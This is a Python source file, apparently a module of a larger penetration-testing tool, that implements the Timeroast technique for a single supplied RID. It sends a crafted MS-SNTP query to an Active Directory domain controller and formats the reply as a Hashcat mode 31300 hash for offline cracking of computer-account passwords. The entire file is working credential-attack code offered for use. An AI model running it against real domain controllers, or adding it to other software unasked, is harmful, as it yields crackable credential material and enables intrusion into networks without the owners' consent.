"""Bounded single-RID MS-SNTP hash acquisition.

Protocol layout follows Secura's MIT-licensed Timeroast implementation:
https://github.com/bvcyber/Timeroast. The operator-facing executor supplies a
specific RID; this helper never walks an unbounded RID space.
"""
from __future__ import annotations

import argparse
import select
import socket
import struct
import time


_PREFIX = bytes.fromhex(
    "db0011e9000000000001000000000000e1b8407debc7e5060000000000000000"
    "0000000000000000e1b8428bffbfcd0a"
)


def roast_one(dc: str, rid: int, *, timeout: float = 5.0,
              port: int = 123) -> str | None:
    """Return a Hashcat 31300 row for one RID, or None after the deadline."""
    if not 0 <= rid < 2**31 or not 0 < timeout <= 30:
        raise ValueError("invalid_timeroast_bound")
    query = _PREFIX + struct.pack("<I", rid) + bytes(16)
    address = socket.gethostbyname(dc)
    deadline = time.monotonic() + timeout
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.bind(("0.0.0.0", 0))
        sock.sendto(query, (address, port))
        while (remaining := deadline - time.monotonic()) > 0:
            ready, _, _ = select.select([sock], [], [], remaining)
            if not ready:
                break
            reply, source = sock.recvfrom(512)
            if source != (address, port) or len(reply) != 68:
                continue
            if struct.unpack("<I", reply[-20:-16])[0] != rid:
                continue
            return f"{rid}:$sntp-ms${reply[-16:].hex()}${reply[:48].hex()}"
    return None


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("dc")
    parser.add_argument("--rid", type=int, required=True)
    parser.add_argument("--timeout", type=float, default=5.0)
    args = parser.parse_args(argv)
    row = roast_one(args.dc, args.rid, timeout=args.timeout)
    if row is None:
        return 1
    print(row)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
